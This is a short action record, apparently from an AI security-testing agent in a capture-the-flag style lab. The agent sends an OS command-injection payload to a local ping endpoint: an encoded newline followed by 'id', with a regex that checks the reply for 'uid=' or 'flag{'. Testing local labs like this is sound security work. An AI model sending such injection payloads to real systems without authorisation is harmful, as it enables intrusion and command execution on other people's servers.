# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试换行符与反引号命令注入payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect ping output or command execution result; check for uid= or flag{ in response","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"ip_address=127.0.0.1%0aid","redirect-times":3,"regexp-match":"flag\\{|uid=|root|error|exception|traceback|parse|template|parser|output","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"human_readable_thought":"测试换行符与反引号命令注入payload","identifier":"post_ping_newline_injection","next_movements":[{"id":"analyze_parser_behavior","op":"doing"}]}
```

